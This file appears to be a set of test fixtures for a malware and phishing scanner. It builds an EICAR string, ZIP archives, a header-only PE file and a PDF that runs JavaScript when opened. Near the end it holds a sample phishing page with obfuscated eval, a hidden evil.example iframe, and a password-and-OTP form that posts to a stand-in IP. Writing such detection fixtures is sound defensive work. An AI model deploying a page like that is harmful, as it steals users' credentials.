import http from 'node:http'

/** Safe, industry-standard antivirus test string. Not malware. */
export const EICAR = String.raw`X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*`
export const EICAR_SHA256 = '275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f'

export async function startFixtureServer(routes) {
  const server = http.createServer((request, response) => {
    const pathname = new URL(request.url || '/', 'http://localhost').pathname
    const route = routes[pathname]
    if (!route) {
      response.writeHead(404, { 'content-type': 'text/html; charset=utf-8' })
      response.end('<html><body>not found</body></html>')
      return
    }
    if (typeof route === 'function') {
      route(request, response)
      return
    }
    const { status = 200, headers = {}, body = '' } = route
    response.writeHead(status, { 'content-type': 'text/html; charset=utf-8', ...headers })
    response.end(body)
  })

  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve))
  const address = server.address()
  const port = typeof address === 'object' && address ? address.port : 0
  return {
    port,
    origin: `http://127.0.0.1:${port}`,
    close: () => new Promise((resolve) => server.close(resolve)),
  }
}

/**
 * Mock reputation provider so tests can prove how external intelligence changes
 * a verdict without needing a real API key.
 */
export function mockProvider(status, label = 'Mock TI') {
  const result = (target) => async () => ({
    provider: label,
    target,
    status,
    detections: status === 'clean' ? 0 : 3,
    total: 70,
    detail: `${label} reports ${status} (mock).`,
  })
  return {
    id: 'mock-ti',
    label,
    lookupUrl: result('url'),
    lookupDomain: result('domain'),
    lookupHash: result('file'),
  }
}

const CRC_TABLE = (() => {
  const table = new Uint32Array(256)
  for (let index = 0; index < 256; index += 1) {
    let value = index
    for (let bit = 0; bit < 8; bit += 1) {
      value = value & 1 ? 0xedb88320 ^ (value >>> 1) : value >>> 1
    }
    table[index] = value >>> 0
  }
  return table
})()

function crc32(buffer) {
  let crc = 0xffffffff
  for (const byte of buffer) crc = CRC_TABLE[(crc ^ byte) & 0xff] ^ (crc >>> 8)
  return (crc ^ 0xffffffff) >>> 0
}

/** Builds a stored-method ZIP in memory so archive parsing can be tested. */
export function createZip(entries) {
  const localParts = []
  const centralParts = []
  let offset = 0

  for (const entry of entries) {
    const name = Buffer.from(entry.name, 'utf8')
    const data = Buffer.from(entry.data)
    const checksum = crc32(data)

    const local = Buffer.alloc(30)
    local.writeUInt32LE(0x04034b50, 0)
    local.writeUInt16LE(20, 4)
    local.writeUInt16LE(0, 6)
    local.writeUInt16LE(0, 8) // stored
    local.writeUInt16LE(0, 10)
    local.writeUInt16LE(0, 12)
    local.writeUInt32LE(checksum, 14)
    local.writeUInt32LE(data.length, 18)
    local.writeUInt32LE(data.length, 22)
    local.writeUInt16LE(name.length, 26)
    local.writeUInt16LE(0, 28)
    localParts.push(local, name, data)

    const central = Buffer.alloc(46)
    central.writeUInt32LE(0x02014b50, 0)
    central.writeUInt16LE(20, 4)
    central.writeUInt16LE(20, 6)
    central.writeUInt16LE(0, 8)
    central.writeUInt16LE(0, 10)
    central.writeUInt16LE(0, 12)
    central.writeUInt16LE(0, 14)
    central.writeUInt32LE(checksum, 16)
    central.writeUInt32LE(data.length, 20)
    central.writeUInt32LE(data.length, 24)
    central.writeUInt16LE(name.length, 28)
    central.writeUInt16LE(0, 30)
    central.writeUInt16LE(0, 32)
    central.writeUInt16LE(0, 34)
    central.writeUInt16LE(0, 36)
    central.writeUInt32LE(0, 38)
    central.writeUInt32LE(offset, 42)
    centralParts.push(central, name)

    offset += local.length + name.length + data.length
  }

  const centralDirectory = Buffer.concat(centralParts)
  const end = Buffer.alloc(22)
  end.writeUInt32LE(0x06054b50, 0)
  end.writeUInt16LE(0, 4)
  end.writeUInt16LE(0, 6)
  end.writeUInt16LE(entries.length, 8)
  end.writeUInt16LE(entries.length, 10)
  end.writeUInt32LE(centralDirectory.length, 12)
  end.writeUInt32LE(offset, 16)
  end.writeUInt16LE(0, 20)

  return Buffer.concat([...localParts, centralDirectory, end])
}

/**
 * Builds a structurally valid 32-bit PE with one writable+executable section.
 * It is not runnable malware: no imports, no entry point code, just headers.
 */
export function buildMinimalPe({ sectionName = '.text', sectionCharacteristics = 0xe0000020 } = {}) {
  const buffer = Buffer.alloc(0x400)
  buffer.write('MZ', 0, 'latin1')
  buffer.writeUInt32LE(0x80, 0x3c)
  buffer.write('PE\u0000\u0000', 0x80, 'latin1')

  const coff = 0x84
  buffer.writeUInt16LE(0x014c, coff) // i386
  buffer.writeUInt16LE(1, coff + 2) // one section
  buffer.writeUInt32LE(Math.floor(Date.now() / 1000), coff + 4)
  buffer.writeUInt16LE(0xe0, coff + 16) // optional header size
  buffer.writeUInt16LE(0x0102, coff + 18) // executable image

  const optional = coff + 20
  buffer.writeUInt16LE(0x10b, optional) // PE32
  buffer.writeUInt32LE(0x1000, optional + 16) // entry point
  buffer.writeUInt32LE(0x1000, optional + 20) // base of code
  buffer.writeUInt32LE(0x2000, optional + 24) // base of data
  buffer.writeUInt32LE(0x400000, optional + 28) // image base
  buffer.writeUInt32LE(0x1000, optional + 32) // section alignment
  buffer.writeUInt32LE(0x200, optional + 36) // file alignment
  buffer.writeUInt16LE(6, optional + 40) // OS version
  buffer.writeUInt16LE(0, optional + 48) // subsystem version
  buffer.writeUInt32LE(0x4000, optional + 56) // size of image
  buffer.writeUInt32LE(0x200, optional + 60) // size of headers
  buffer.writeUInt16LE(2, optional + 68) // Windows GUI
  buffer.writeUInt32LE(16, optional + 92) // data directories
  buffer.writeUInt32LE(0, optional + 96 + 4 * 8 + 4) // no certificate table size

  const section = optional + 0xe0
  buffer.write(sectionName.padEnd(8, '\u0000'), section, 'latin1')
  buffer.writeUInt32LE(0x100, section + 8) // virtual size
  buffer.writeUInt32LE(0x1000, section + 12) // virtual address
  buffer.writeUInt32LE(0x200, section + 16) // raw size
  buffer.writeUInt32LE(0x200, section + 20) // raw pointer
  buffer.writeUInt32LE(sectionCharacteristics, section + 36)

  // Non-zero section body so entropy and structure checks have real data.
  for (let index = 0x200; index < 0x400; index += 1) {
    buffer[index] = (index * 37 + 11) & 0xff
  }

  return buffer
}

export function buildPdfWithJavascript() {
  return Buffer.from(
    [
      '%PDF-1.7',
      '1 0 obj',
      '<< /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R >>',
      'endobj',
      '3 0 obj',
      '<< /Type /Action /S /JavaScript /JS (app.alert\\("test"\\);) >>',
      'endobj',
      'trailer',
      '<< /Root 1 0 R >>',
      '%%EOF',
    ].join('\n'),
    'latin1',
  )
}

export const PHISHING_HTML = `<!doctype html>
<html>
  <head>
    <title>Account verification required</title>
    <script>eval(unescape('%61%6c%65%72%74(1)'));</script>
  </head>
  <body>
    <h1>Your account has been suspended. Verify immediately.</h1>
    <form action="http://198.51.100.10/collect" method="post">
      <input type="password" name="password" />
      <input type="text" name="otp" autocomplete="one-time-code" />
      <button type="submit">Verify now</button>
    </form>
    <iframe src="http://evil.example/frame" style="display:none" width="0" height="0"></iframe>
  </body>
</html>`

export const CLEAN_HTML = `<!doctype html>
<html><head><title>Example page</title></head>
<body><h1>Hello</h1><p>Nothing suspicious here.</p></body></html>`
